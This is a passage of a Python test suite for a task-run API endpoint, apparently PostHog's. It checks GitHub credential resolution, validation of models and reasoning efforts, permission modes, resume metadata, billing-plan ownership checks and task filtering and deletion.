            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "branch": "main",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["pr_authorship_mode"] == "user"
        assert task_run.state["run_source"] == "manual"
        assert task_run.state["pr_base_branch"] == "main"
        assert task_run.state["github_credential_source"] == "server_integration"
        task.refresh_from_db()
        assert task.github_user_integration_id == user_integration.id
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_gitlab_task_never_resolves_github_identity(self, mock_workflow):
        gitlab_integration = Integration.objects.create(
            team=self.team,
            kind="gitlab",
            config={"hostname": "https://gitlab.com", "path_with_namespace": "posthog/posthog"},
            sensitive_config={"access_token": "token123"},
        )
        task = self.create_task()
        task.repository = "posthog/posthog"
        task.repositories = ["posthog/posthog"]
        task.repository_integration_id = gitlab_integration.id
        task.created_by = self.user
        task.save(update_fields=["repository", "repositories", "repository_integration_id", "created_by"])
        _grant_user_github_access(self.user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "interactive", "branch": "main", "pr_authorship_mode": "user", "run_source": "manual"},
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK, response.json()
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["pr_authorship_mode"] == "bot"
        task.refresh_from_db()
        assert (task.github_integration_id, task.github_user_integration_id) == (None, None)
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_caches_github_user_token_backcompat(self, mock_workflow):
        """Backward-compat: callers that ship ``github_user_token`` have it cached per-run."""
        task = self.create_task()
        task.repository = "posthog/posthog"
        task.save(update_fields=["repository"])
        github_user_token = "ghu_test_token"

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "branch": "main",
                "pr_authorship_mode": "user",
                "run_source": "manual",
                "github_user_token": github_user_token,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert get_cached_github_user_token(str(task_run.id)) == github_user_token
        assert task_run.state["github_credential_source"] == "caller_token"
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_accepts_token_even_without_linked_identity(self, mock_workflow):
        """A caller-supplied token satisfies the preflight on its own (no identity required)."""
        task = self.create_task()
        task.repository = "posthog/posthog"
        task.save(update_fields=["repository"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
                "github_user_token": "ghu_manual_token",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("gpt_5_3_low", "codex", "gpt-5.3-codex", "low", "openai"),
            ("gpt_5_3_medium", "codex", "gpt-5.3-codex", "medium", "openai"),
            ("gpt_5_3_high", "codex", "gpt-5.3-codex", "high", "openai"),
            ("gpt_5_5_xhigh", "codex", "gpt-5.5", "xhigh", "openai"),
            ("gpt_5_6_sol_xhigh", "codex", "gpt-5.6-sol", "xhigh", "openai"),
            ("gpt_5_6_sol_max", "codex", "gpt-5.6-sol", "max", "openai"),
            ("gpt_5_6_luna_xhigh", "codex", "gpt-5.6-luna", "xhigh", "openai"),
            ("gpt_5_6_luna_max", "codex", "gpt-5.6-luna", "max", "openai"),
            ("glm_5_3_high", "claude", "zai-org/glm-5.3", "high", "anthropic"),
            ("glm_5_3_max", "claude", "zai-org/glm-5.3", "max", "anthropic"),
        ]
    )
    # GLM is gated, and this case is about the metadata a run persists rather than about
    # entitlement, so the flag is granted here and gating is covered in `test_feature_flags`.
    @patch(
        "products.tasks.backend.feature_flags.posthoganalytics.feature_enabled",
        side_effect=lambda flag, *args, **kwargs: flag == "posthog-code-glm-model",
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_runtime_metadata(
        self, _case_name, runtime_adapter, model, reasoning_effort, provider, mock_workflow, _mock_flag
    ):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "runtime_adapter": runtime_adapter,
                "model": model,
                "reasoning_effort": reasoning_effort,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        latest_run = response.json()["latest_run"]
        task_run = TaskRun.objects.get(id=latest_run["id"])
        assert task_run.state["runtime_adapter"] == runtime_adapter
        assert task_run.state["provider"] == provider
        assert task_run.state["model"] == model
        assert task_run.state["reasoning_effort"] == reasoning_effort
        assert latest_run["runtime_adapter"] == runtime_adapter
        assert latest_run["provider"] == provider
        assert latest_run["model"] == model
        assert latest_run["reasoning_effort"] == reasoning_effort
        mock_workflow.assert_called_once()

    @override_settings(DEBUG=False)
    @patch("products.tasks.backend.feature_flags.posthoganalytics.feature_enabled", return_value=False)
    @patch("products.tasks.backend.feature_flags.get_required_model_flag", return_value=GATED_MODEL_FLAG)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_a_gated_model_the_caller_cannot_access(
        self, mock_workflow, _mock_required_flag, mock_feature_enabled
    ):
        # The Desktop picker hides gated models, but a stored preference or a direct API
        # call reaches this endpoint without one, so the entitlement is re-checked here.
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "runtime_adapter": "claude",
                "model": "moonshotai/kimi-k3",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["attr"] == "model"
        assert mock_feature_enabled.call_args.args[0] == GATED_MODEL_FLAG
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_context_window_and_fast_mode(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "runtime_adapter": "claude",
                "model": "claude-sonnet-5",
                "context_window": "200k",
                "fast_mode": False,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        latest_run = response.json()["latest_run"]
        task_run = TaskRun.objects.get(id=latest_run["id"])
        assert task_run.state["context_window"] == "200k"
        assert task_run.state["fast_mode"] is False
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_unsupported_context_window(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "claude",
                "model": "claude-sonnet-5",
                "context_window": "500k",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_choice",
            "detail": '"500k" is not a valid choice.',
            "attr": "context_window",
        }
        mock_workflow.assert_not_called()

    @parameterized.expand([("plan",), ("auto",), ("read-only",), ("full-access",)])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_preserves_codex_initial_permission_mode(self, initial_permission_mode, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "runtime_adapter": "codex",
                "model": "gpt-5.4",
                "initial_permission_mode": initial_permission_mode,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["initial_permission_mode"] == initial_permission_mode
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            (
                "claude_rejects_codex_mode",
                "claude",
                "claude-opus-4-6",
                "full-access",
                "Invalid choice 'full-access' for runtime_adapter 'claude'. Supported values: 'default', 'acceptEdits', 'plan', 'bypassPermissions', 'auto'.",
            ),
            (
                "codex_rejects_claude_mode",
                "codex",
                "gpt-5.4",
                "bypassPermissions",
                "Invalid choice 'bypassPermissions' for runtime_adapter 'codex'. Supported values: 'plan', 'auto', 'read-only', 'full-access'.",
            ),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_mismatched_permission_mode(
        self,
        _case_name,
        runtime_adapter,
        model,
        initial_permission_mode,
        expected_detail,
        mock_workflow,
    ):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "runtime_adapter": runtime_adapter,
                "model": model,
                "initial_permission_mode": initial_permission_mode,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_input",
            "detail": expected_detail,
            "attr": "initial_permission_mode",
        }
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_user_authorship_without_github_identity(self, mock_workflow):
        task = self.create_task()
        task.repository = "posthog/posthog"
        task.save(update_fields=["repository"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["code"] == "github_authorization_required"
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_user_authorship_when_refresh_token_expired(self, mock_workflow):
        task = self.create_task()
        task.repository = "posthog/posthog"
        task.created_by = self.user
        task.save(update_fields=["repository", "created_by"])
        integration = _grant_user_github_access(self.user)
        integration.config["user_refresh_token_expires_at"] = int(time.time()) - 1
        integration.save(update_fields=["config"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["code"] == "github_authorization_required"
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_non_creator_with_404(self, mock_workflow: MagicMock) -> None:
        # Cross-user run attempts are blocked at the queryset level: a teammate
        # cannot see (let alone run) someone else's task. The previous
        # `github_authorization_required` 400 path is now unreachable for
        # non-creators and is superseded by this 404.
        task = self.create_task(created_by=self.user)
        task.repository = "posthog/posthog"
        task.save(update_fields=["repository"])
        _grant_user_github_access(self.user)
        requester = self.create_organization_user()
        self.client.force_authenticate(requester)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_404_NOT_FOUND
        assert not TaskRun.objects.filter(task=task).exists()
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_user_authorship_when_access_token_missing(self, mock_workflow: MagicMock) -> None:
        task = self.create_task(created_by=self.user)
        task.repository = "posthog/posthog"
        task.save(update_fields=["repository"])
        integration = _grant_user_github_access(self.user)
        sensitive_config = dict(integration.sensitive_config)
        sensitive_config.pop("user_access_token")
        integration.sensitive_config = sensitive_config
        integration.save(update_fields=["sensitive_config"])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["code"] == "github_authorization_required"
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("missing_model_with_effort", {"runtime_adapter": "codex", "reasoning_effort": "high"}, "model"),
            ("missing_model", {"runtime_adapter": "codex"}, "model"),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_incomplete_runtime_selection(self, _case_name, payload, expected_attr, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            payload,
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_input",
            "detail": "This field is required when selecting a cloud runtime.",
            "attr": expected_attr,
        }
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("gpt_5_xhigh", "gpt-5", "xhigh", "low, medium, high"),
            ("gpt_5_4_max", "gpt-5.4", "max", "low, medium, high, xhigh"),
            ("gpt_5_5_max", "gpt-5.5", "max", "low, medium, high, xhigh"),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_unsupported_codex_reasoning_effort(
        self, _case_name, model, reasoning_effort, supported_values, mock_workflow
    ):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "codex",
                "model": model,
                "reasoning_effort": reasoning_effort,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_input",
            "detail": (
                f"Reasoning effort '{reasoning_effort}' is not supported for runtime_adapter 'codex' "
                f"and model '{model}'. Supported values: {supported_values}."
            ),
            "attr": "reasoning_effort",
        }
        mock_workflow.assert_not_called()

    @parameterized.expand(
        [
            ("unknown_model", "claude-sonnet-4-5", "high", "none"),
            ("glm_medium", "zai-org/glm-5.3", "medium", "low, high, max"),
        ]
    )
    @patch("products.tasks.backend.presentation.serializers.posthoganalytics.capture")
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_unsupported_claude_reasoning_effort(
        self, _case_name, model, reasoning_effort, supported_values, mock_workflow, mock_capture
    ):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "claude",
                "model": model,
                "reasoning_effort": reasoning_effort,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_input",
            "detail": (
                f"Reasoning effort '{reasoning_effort}' is not supported for runtime_adapter 'claude' "
                f"and model '{model}'. Supported values: {supported_values}."
            ),
            "attr": "reasoning_effort",
        }
        mock_workflow.assert_not_called()

        # The rejection used to be visible only in the client's 400 response; it must also
        # be captured server-side so recurring bad model/effort combos are queryable.
        # assert_any_call because create_task() itself fires a "task_created" capture.
        mock_capture.assert_any_call(
            distinct_id=str(self.user.distinct_id),
            event="task run reasoning effort rejected",
            properties={
                "runtime_adapter": "claude",
                "model": model,
                "reasoning_effort": reasoning_effort,
                "error": (
                    f"Reasoning effort '{reasoning_effort}' is not supported for runtime_adapter 'claude' "
                    f"and model '{model}'. Supported values: {supported_values}."
                ),
            },
            groups=ANY,
        )

    @parameterized.expand(
        [
            ("low",),
            ("medium",),
            ("high",),
            ("xhigh",),
            ("max",),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_accepts_fable_reasoning_effort(self, reasoning_effort, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "claude",
                "model": "claude-fable-5",
                "reasoning_effort": reasoning_effort,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        latest_run = response.json()["latest_run"]
        task_run = TaskRun.objects.get(id=latest_run["id"])
        assert task_run.state["model"] == "claude-fable-5"
        assert task_run.state["reasoning_effort"] == reasoning_effort
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("low",),
            ("medium",),
            ("high",),
            # xhigh is load-bearing: ReviewHog pins it for its one-shot and review runs.
            ("xhigh",),
            ("ultracode",),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_accepts_claude_sonnet_5_reasoning_effort(self, reasoning_effort, mock_workflow):
        # claude-sonnet-5 was missing from the supported-model map, so every reasoning_effort
        # (including these valid ones) was rejected with "Supported values: none."
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "claude",
                "model": "claude-sonnet-5",
                "reasoning_effort": reasoning_effort,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        latest_run = response.json()["latest_run"]
        task_run = TaskRun.objects.get(id=latest_run["id"])
        assert task_run.state["model"] == "claude-sonnet-5"
        assert task_run.state["reasoning_effort"] == reasoning_effort
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("xhigh",),
            ("ultracode",),
        ]
    )
    @patch("products.tasks.backend.presentation.serializers.posthoganalytics.capture")
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_unsupported_claude_sonnet_4_6_reasoning_effort(
        self, reasoning_effort, mock_workflow, mock_capture
    ):
        # claude-sonnet-4-6 lists low/medium/high/max but not xhigh, so it gets no ultracode either
        # (claude-sonnet-5 accepts the full set, ReviewHog pins its xhigh). This pins the "Supported
        # values: <non-empty list>" message and confirms the rejection capture also fires for a
        # model with some supported efforts.
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "claude",
                "model": "claude-sonnet-4-6",
                "reasoning_effort": reasoning_effort,
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_input",
            "detail": (
                f"Reasoning effort '{reasoning_effort}' is not supported for runtime_adapter 'claude' "
                "and model 'claude-sonnet-4-6'. Supported values: low, medium, high, max."
            ),
            "attr": "reasoning_effort",
        }
        mock_workflow.assert_not_called()

        # assert_any_call because create_task() itself fires a "task_created" capture.
        mock_capture.assert_any_call(
            distinct_id=str(self.user.distinct_id),
            event="task run reasoning effort rejected",
            properties={
                "runtime_adapter": "claude",
                "model": "claude-sonnet-4-6",
                "reasoning_effort": reasoning_effort,
                "error": (
                    f"Reasoning effort '{reasoning_effort}' is not supported for runtime_adapter 'claude' "
                    "and model 'claude-sonnet-4-6'. Supported values: low, medium, high, max."
                ),
            },
            groups=ANY,
        )

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_derives_provider_from_runtime_adapter(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "runtime_adapter": "codex",
                "model": "gpt-5.3-codex",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        latest_run = response.json()["latest_run"]
        task_run = TaskRun.objects.get(id=latest_run["id"])
        assert task_run.state["provider"] == "openai"
        assert latest_run["provider"] == "openai"
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_user_authorship_without_github_identity_when_no_repo(self, mock_workflow):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["code"] == "github_authorization_required"
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_user_integration_when_no_repo(self, mock_workflow):
        task = self.create_task(created_by=self.user)
        user_integration = _grant_user_github_access(self.user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task.refresh_from_db()
        assert task.github_user_integration_id == user_integration.id
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_falls_back_to_team_integration_when_no_user_integration(self, mock_workflow):
        integration = Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        task = self.create_task(created_by=self.user)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "pr_authorship_mode": "user",
                "run_source": "manual",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task.refresh_from_db()
        task_run = task.latest_run
        assert task_run is not None
        assert task.github_integration_id == integration.id
        assert task.github_user_integration_id is None
        assert task_run.state["pr_authorship_mode"] == "bot"
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_resume_carries_forward_pr_authorship_metadata(self, mock_workflow):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={
                "pr_authorship_mode": "bot",
                "run_source": "signal_report",
                "signal_report_id": "report-123",
                "pr_base_branch": "main",
                "runtime_adapter": "codex",
                "model": "gpt-5.3-codex",
                "reasoning_effort": "medium",
                "context_window": "1m",
                "fast_mode": True,
                "snapshot_external_id": "snap-1",
                "snapshot_mount_path": DEFAULT_SANDBOX_WORKING_DIR,
            },
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "resume_from_run_id": str(previous_run.id),
                "pending_user_message": "Please continue",
                "github_user_token": "ghu_resume_token",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        task_run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert task_run.state["pr_authorship_mode"] == "bot"
        assert task_run.state["run_source"] == "signal_report"
        assert task_run.state["signal_report_id"] == "report-123"
        assert task_run.state["snapshot_external_id"] == "snap-1"
        assert task_run.state["pr_base_branch"] == "main"
        assert task_run.state["runtime_adapter"] == "codex"
        assert task_run.state["provider"] == "openai"
        assert task_run.state["model"] == "gpt-5.3-codex"
        assert task_run.state["reasoning_effort"] == "medium"
        assert task_run.state["context_window"] == "1m"
        assert task_run.state["fast_mode"] is True
        # Token passed on a BOT resume must not be cached — only USER mode runs use it.
        assert get_cached_github_user_token(str(task_run.id)) is None

    @parameterized.expand(
        [(None, None), ("own-subscription", "own-subscription"), ("posthog-gateway", "posthog-gateway")]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_resume_requires_explicit_claude_billing_choice(
        self, requested: str | None, expected: str | None, mock_workflow: MagicMock
    ) -> None:
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={"runtime_adapter": "claude", "claude_model_access": "own-subscription"},
        )
        payload = {"mode": "interactive", "resume_from_run_id": str(previous_run.id)}
        if requested is not None:
            payload["claude_model_access"] = requested

        response = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV).post(
            f"/api/projects/@current/tasks/{task.id}/run/", payload, format="json"
        )

        if expected is None:
            assert response.status_code == status.HTTP_400_BAD_REQUEST
            assert response.json()["attr"] == "claude_model_access"
            assert task.runs.count() == 1
            mock_workflow.assert_not_called()
            return

        assert response.status_code == status.HTTP_200_OK
        run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert run.state["claude_model_access"] == expected
        if expected == "own-subscription":
            assert response.json()["latest_run"]["state"]["claude_subscription_user_id"] == self.user.id
        mock_workflow.assert_called_once()

    @parameterized.expand([("claude", "claude-sonnet-4-5"), ("codex", "gpt-5.4")])
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_stores_the_plan_choice_and_its_owner_for_each_adapter(
        self, adapter: str, model: str, mock_workflow: MagicMock
    ) -> None:
        task = self.create_task()

        response = self._oauth_client(ARRAY_APP_CLIENT_ID_DEV).post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "runtime_adapter": adapter,
                "model": model,
                f"{adapter}_model_access": "own-subscription",
            },
            format="json",
        )

        assert response.status_code == status.HTTP_200_OK
        run = TaskRun.objects.get(id=response.json()["latest_run"]["id"])
        assert run.state[f"{adapter}_model_access"] == "own-subscription"
        assert run.state[f"{adapter}_subscription_user_id"] == self.user.id
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [(action, adapter) for action in ("start", "resume_in_cloud") for adapter in ("claude", "codex")]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_launch_refuses_a_run_on_another_users_plan(
        self, action: str, adapter: str, mock_workflow: MagicMock
    ) -> None:
        task = self.create_task()
        run = task.create_run(environment=TaskRun.Environment.CLOUD)
        run.state = {
            **(run.state or {}),
            f"{adapter}_model_access": "own-subscription",
            f"{adapter}_subscription_user_id": self.user.id + 1,
        }
        run.save(update_fields=["state"])

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/{action}/")

        assert response.status_code == status.HTTP_403_FORBIDDEN
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_resume_rejects_inherited_invalid_reasoning_effort(self, mock_workflow):
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={
                "runtime_adapter": "codex",
                "model": "gpt-5.4",
                "reasoning_effort": "max",
            },
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {
                "mode": "interactive",
                "resume_from_run_id": str(previous_run.id),
            },
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json() == {
            "type": "validation_error",
            "code": "invalid_input",
            "detail": (
                "Reasoning effort 'max' is not supported for runtime_adapter 'codex' "
                "and model 'gpt-5.4'. Supported values: low, medium, high, xhigh."
            ),
            "attr": "reasoning_effort",
        }
        mock_workflow.assert_not_called()

    @override_settings(DEBUG=False)
    @patch(
        "products.tasks.backend.feature_flags.posthoganalytics.feature_enabled",
        side_effect=lambda flag, *_args, **_kwargs: flag == "tasks",
    )
    @patch("products.tasks.backend.feature_flags.get_required_model_flag", return_value=GATED_MODEL_FLAG)
    @patch("products.tasks.backend.facade.api.get_required_model_flag", return_value=GATED_MODEL_FLAG)
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_resume_rejects_inherited_gated_model(
        self, mock_workflow, _mock_facade_required_flag, _mock_required_flag, mock_feature_enabled
    ):
        # A resume omits `model`, so the serializer sees None and passes. The inherited
        # model is the one that actually runs, so entitlement is re-checked after it lands.
        task = self.create_task()
        previous_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={"runtime_adapter": "claude", "model": "moonshotai/kimi-k3"},
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "interactive", "resume_from_run_id": str(previous_run.id)},
            format="json",
        )

        assert response.status_code == status.HTTP_400_BAD_REQUEST
        assert response.json()["attr"] == "model"
        assert mock_feature_enabled.call_args.args[0] == GATED_MODEL_FLAG
        mock_workflow.assert_not_called()

    def test_run_endpoint_rejects_invalid_sandbox_environment_id(self):
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"sandbox_environment_id": "550e8400-e29b-41d4-a716-446655440000"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["detail"], "Invalid sandbox_environment_id")

    @parameterized.expand(
        [
            # (filter_param, filter_value, task_repos, expected_task_indices)
            ("repository", "posthog/posthog", ["posthog/posthog", "posthog/posthog-js", "other/posthog"], [0]),
            ("repository", "posthog", ["posthog/posthog", "posthog/posthog-js", "other/posthog"], [0, 2]),
            ("repository", "posthog-js", ["posthog/posthog", "posthog/posthog-js", "other/posthog-js"], [1, 2]),
            ("organization", "posthog", ["posthog/posthog", "posthog/posthog-js", "other/posthog"], [0, 1]),
            ("organization", "other", ["posthog/posthog", "other/repo1", "other/repo2"], [1, 2]),
            # Case insensitive tests
            ("repository", "PostHog/PostHog", ["posthog/posthog", "posthog/posthog-js"], [0]),
            ("repository", "PostHog", ["posthog/posthog", "other/posthog"], [0, 1]),
            ("organization", "PostHog", ["posthog/posthog", "posthog/posthog-js", "other/repo"], [0, 1]),
        ]
    )
    def test_filter_by_repository_and_organization(self, filter_param, filter_value, task_repos, expected_indices):
        tasks = []
        for i, repo in enumerate(task_repos):
            task = Task.objects.create(
                team=self.team,
                title=f"Task {i}",
                description="Description",
                origin_product=Task.OriginProduct.USER_CREATED,
                repository=repo,
            )
            tasks.append(task)

        response = self.client.get(f"/api/projects/@current/tasks/?{filter_param}={filter_value}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        task_ids = [t["id"] for t in data["results"]]
        expected_task_ids = [str(tasks[i].id) for i in expected_indices]

        self.assertEqual(len(task_ids), len(expected_task_ids))
        for expected_id in expected_task_ids:
            self.assertIn(expected_id, task_ids)

    def test_delete_task_soft_deletes(self):
        task = self.create_task("Task to delete")

        response = self.client.delete(f"/api/projects/@current/tasks/{task.id}/")
        self.assertEqual(response.status_code, status.HTTP_204_NO_CONTENT)

        task.refresh_from_db()
        self.assertTrue(task.deleted)
        self.assertIsNotNone(task.deleted_at)

    def test_deleted_tasks_not_in_list(self):
        task1 = self.create_task("Active Task")
        task2 = self.create_task("Deleted Task")
        task2.soft_delete()

        response = self.client.get("/api/projects/@current/tasks/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data["results"]), 1)
        self.assertEqual(data["results"][0]["id"], str(task1.id))

